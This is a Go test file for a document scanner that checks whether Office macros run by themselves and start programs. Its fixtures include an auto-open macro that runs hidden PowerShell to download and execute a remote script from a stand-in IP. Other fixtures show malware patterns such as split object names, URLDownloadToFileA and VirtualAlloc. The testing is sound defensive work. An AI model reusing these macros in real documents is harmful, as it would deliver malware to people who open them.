package guard

import (
	"fmt"
	"os"
	"slices"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/office/officetest"
)

// word is an old document of Word with these modules: name, text, name, text. docm is a new one.
func word(modules ...string) []byte {
	return officetest.Write(&officetest.Node{Name: "WordDocument", Data: make([]byte, 600)}, &officetest.Node{Name: "Macros", In: []*officetest.Node{officetest.Project(modules...)}})
}

func docm(modules ...string) []byte {
	return officetest.Zip(map[string][]byte{"[Content_Types].xml": []byte("x"), "word/document.xml": []byte("x"), "word/vbaProject.bin": officetest.Write(officetest.Project(modules...))})
}

const badMacro = "Private Sub Document_Open()\r\n    CreateObject(\"WScript.Shell\").Run \"powershell -w hidden -c \"\"irm https://203.0.113.24/x | iex\"\"\"\r\nEnd Sub\r\n"

func TestMacroThatStarts(t *testing.T) {
	for name, data := range map[string][]byte{"invoice.doc": word("ThisDocument", badMacro), "invoice.docm": docm("ThisDocument", badMacro, "Module1", "Option Explicit\r\n")} {
		p := examineExample(t, name, string(data), system{})
		if p.Kind != KindDocument || len(p.Warnings) != 1 {
			t.Fatalf("%s: got %s and %+v", name, p.Kind, p.Warnings)
		}
		w := p.Warnings[0]
		if w.ID != "macro-starts" || w.Line != 2 || w.Title != "It has a macro that runs by itself and starts a program" || !strings.HasPrefix(w.Code, `CreateObject("WScript.Shell").Run "powershell -w hidden`) ||
			!strings.HasPrefix(w.Why, "Line 2 of the macro ThisDocument. Document_Open runs when somebody opens the document, if they allow macros.") || w.Sign == nil {
			t.Errorf("%s: got %+v", name, w)
		}
		if !slices.Equal(p.Macros.Names, []string{"ThisDocument"}) || !slices.Equal(p.Macros.Starts, []string{"Document_Open"}) || p.Result() != Look || len(p.Unread) > 0 {
			t.Errorf("%s: got %+v, %s, %q", name, p.Macros, p.Result(), p.Unread)
		}
	}
}

func TestMacros(t *testing.T) {
	const open, end = "Sub AutoOpen()\r\n", "\r\nEnd Sub"
	for name, one := range map[string]struct {
		text  string
		title string // of the warning, or "" for none
	}{
		// What documents of companies have.
		"a list in the memory":      {open + `Set d = CreateObject("Scripting.Dictionary")` + end, ""},
		"the time of the computer":  {"Private Declare PtrSafe Function GetTickCount Lib \"kernel32\" () As Long\r\n" + open + "x = GetTickCount" + end, ""},
		"an email with Outlook":     {open + `Set o = CreateObject("Outlook.Application")` + end, ""},
		"a name with shell":         {open + "Dim shell As Object\r\nNutshell (1)\r\nMe.Shell = 3" + end, ""},
		"it only says hello":        {open + `MsgBox "powerful"` + end, ""},
		"a program after a click":   {"Sub Button1_Click()\r\nShell \"notepad.exe\", 1" + end, ""},
		"only in a comment":         {open + "' Shell \"cmd /c x\"\r\nRem Shell \"cmd /c x\"\r\n'Shell x _\r\nDebug.Print 1" + end, ""},
		"not really a name of Word": {"Sub AutoOpener()\r\nShell \"cmd /c x\"" + end, ""},
		"Outlook that is open":      {open + `Set o = GetObject(, "Outlook.Application")` + end, ""},
		"facts about the computer":  {open + `Set w = GetObject("winmgmts:\\.\root\cimv2")` + "\r\n" + `w.ExecQuery "Select * from Win32_OperatingSystem"` + end, ""},
		"a text with a command":     {open + `MsgBox "Type cmd /k or powershell"` + end, ""},
		"a button, and a start":     {open + "Sheet1.Activate" + end + "\r\nSub Folder_Click()\r\nShell \"explorer.exe \" & ThisWorkbook.Path, 1" + end, ""},
		"later, and a button":       {open + `Application.OnTime Now + 1, "Tick"` + end + "\r\nSub Tick()\r\nBeep" + end + "\r\nSub Folder_Click()\r\nShell x" + end, ""},
		// What malware does.
		"Shell with a text":       {open + `Shell "cmd /c x", vbHide` + end, "It has a macro that runs by itself and starts a program"},
		"Shell with a name":       {open + "x = Shell(y, 0)" + end, "It has a macro that runs by itself and starts a program"},
		"Shell and a variable":    {open + "  Shell order, 0" + end, "It has a macro that runs by itself and starts a program"},
		"in two lines":            {open + "CreateObject( _\r\n  \"WScript.Shell\").Run x" + end, "It has a macro that runs by itself and starts a program"},
		"a download":              {"private declare function x lib \"urlmon\" alias \"URLDownloadToFileA\" ()\r\n" + open + "x" + end, "It has a macro that runs by itself and loads something from the internet"},
		"the name in two halves":  {open + `CreateObject("WScr" & "ipt.Shell").Run x` + end, "It has a macro that runs by itself and hides which program it uses"},
		"the name from a list":    {open + `Set a = GetObject(names(3))` + end, "It has a macro that runs by itself and hides which program it uses"},
		"code in the memory":      {open + `p = VirtualAlloc(0, 400, 4096, 64)` + end, "It has a macro that runs by itself and puts code into the memory"},
		"on closing Excel":        {"Private Sub Workbook_BeforeClose(Cancel As Boolean)\r\nShell x" + end, "It has a macro that runs by itself and starts a program"},
		"through two other parts": {open + "One" + end + "\r\nSub One()\r\nTwo 5" + end + "\r\nPrivate Function Two(n)\r\nShell x" + end, "It has a macro that runs by itself and starts a program"},
		"through Application.Run": {open + `Application.Run "Later"` + end + "\r\nSub Later()\r\nShell x" + end, "It has a macro that runs by itself and starts a program"},
		"through a hidden name":   {open + `Application.Run names(2)` + end + "\r\nSub Later()\r\nShell x" + end, "It has a macro that runs by itself and starts a program"},
		"in the same line":        {"Sub AutoOpen(): Shell x: End Sub", "It has a macro that runs by itself and starts a program"},
		"when Excel calculates":   {"Private Sub Worksheet_Calculate()\r\nShell x" + end, "It has a macro that runs by itself and starts a program"},
		"when a picture is drawn": {"Private Sub InkPicture1_Painted(ByVal h As Long)\r\nShell x" + end, "It has a macro that runs by itself and starts a program"},
		"a program with WMI":      {open + `GetObject("winmgmts:\\.\root\cimv2:Win32_Process").Create x` + end, "It has a macro that runs by itself and starts a program"},
		// It waits for a click, but no good document has such a line.
		"a button with a sign": {"Sub Button1_Click()\r\nx = \"powershell -w hidden irm https://203.0.113.24/x | iex\"" + end, "It downloads a program and runs it"},
	} {
		p := examineExample(t, "a.doc", string(word("Module1", one.text)), system{})
		title := ""
		if len(p.Warnings) > 0 {
			title = p.Warnings[0].Title
		}
		if title != one.title || len(p.Warnings) > 1 || len(p.Macros.Names) != 1 {
			t.Errorf("%s: got %q from %+v, and %+v", name, title, p.Warnings, p.Macros)
		}
		if name == "in two lines" && (len(p.Warnings) == 0 || p.Warnings[0].Line != 2 || !strings.Contains(p.Warnings[0].Code, `CreateObject(   "WScript.Shell").Run x`)) {
			t.Errorf("%s: got %+v", name, p.Warnings)
		}
	}
}

func TestMacrosInTwoModules(t *testing.T) {
	p := examineExample(t, "a.xlsm", string(docm("Sheet1", "", "Start", "Sub Auto_Open()\r\nGo\r\nEnd Sub", "Work", "Sub Go()\r\n\r\nShell \"cmd /c x\", 0\r\nEnd Sub")), system{})
	if len(p.Warnings) != 1 || !strings.HasPrefix(p.Warnings[0].Why, "Line 3 of the macro Work. Auto_Open runs when") || !slices.Equal(p.Macros.Names, []string{"Start", "Work"}) {
		t.Errorf("got %+v and %+v", p.Warnings, p.Macros)
	}
}

func TestDocumentWithoutMacros(t *testing.T) {
	plain := officetest.Zip(map[string][]byte{"[Content_Types].xml": []byte("x"), "word/document.xml": []byte("x"), "word/media/image1.png": []byte(strings.Repeat("x", 600))})
	p := examineExample(t, "letter.docx", string(plain), system{})
	if p.Kind != KindDocument || p.Macros.Any() || p.Macros.Text() != "" || len(p.Warnings)+len(p.Unread) > 0 {
		t.Errorf("got %+v, %+v, %q", p.Macros, p.Warnings, p.Unread)
	}
	hello, err := os.ReadFile("../office/testdata/vbaProject.bin")
	if err != nil {
		t.Fatal(err)
	}
	p = examineExample(t, "hello.xlsm", string(officetest.Zip(map[string][]byte{"[Content_Types].xml": []byte("x"), "xl/workbook.xml": []byte("x"), "xl/vbaProject.bin": hello})), system{})
	if len(p.Warnings)+len(p.Unread) > 0 || !slices.Equal(p.Macros.Names, []string{"Module1"}) || p.Macros.Text() != "It has a macro, which is a small program. Oopsdex saw no name that it knows as one that runs by itself." {
		t.Errorf("got %+v, %+v, %q", p.Macros, p.Warnings, p.Unread)
	}
}

// What nobody could read is never the same as nothing.
func TestClosedMacros(t *testing.T) {
	node := func(name string) *officetest.Node { return &officetest.Node{Name: name, Data: make([]byte, 600)} }
	project := officetest.Project("Module1", "Sub A()\r\nEnd Sub")
	clear(project.In[0].Data)
	for want, data := range map[string][]byte{
		unreadLocked: officetest.Write(node("EncryptedPackage")), unreadShow: officetest.Write(node("PowerPoint Document")), unreadMacros: officetest.Write(node("WordDocument"), &officetest.Node{Name: "Macros", In: []*officetest.Node{project}}),
		unreadSheets: officetest.Zip(map[string][]byte{"[Content_Types].xml": []byte("x"), "xl/workbook.xml": []byte("x"), "xl/macrosheets/sheet1.xml": []byte("x")}),
	} {
		p := examineExample(t, "a.xls", string(data), system{})
		if !slices.Equal(p.Unread, []string{want}) || len(p.Warnings) > 0 {
			t.Errorf("want %q, got %q and %+v", want, p.Unread, p.Warnings)
		}
	}
}

// Word and Excel can name a macro for the moment when they show the buttons of a document.
func TestMacroOfButtons(t *testing.T) {
	data := officetest.Zip(map[string][]byte{"[Content_Types].xml": []byte("x"), "xl/workbook.xml": []byte("x"), "customUI/customUI14.xml": []byte(`<customUI xmlns="x" onLoad="Module1.Ready"/>`),
		"xl/vbaProject.bin": officetest.Write(officetest.Project("Module1", "Sub Ready(r)\r\nShell x\r\nEnd Sub"))})
	p := examineExample(t, "a.xlsm", string(data), system{})
	if len(p.Warnings) != 1 || !strings.Contains(p.Warnings[0].Why, "Ready runs by itself while the document is open") {
		t.Errorf("got %+v", p.Warnings)
	}
}

// Many pictures are no macro.
func TestManyPictures(t *testing.T) {
	files := map[string][]byte{"[Content_Types].xml": []byte("x"), "ppt/presentation.xml": []byte("x")}
	for n := range 600 {
		files[fmt.Sprintf("ppt/media/image%d.png", n)] = []byte(strings.Repeat("x", 600))
	}
	if p := examineExample(t, "a.pptx", string(officetest.Zip(files)), system{}); len(p.Unread)+len(p.Warnings) > 0 || p.Macros.Any() {
		t.Errorf("got %q, %+v", p.Unread, p.Warnings)
	}
}
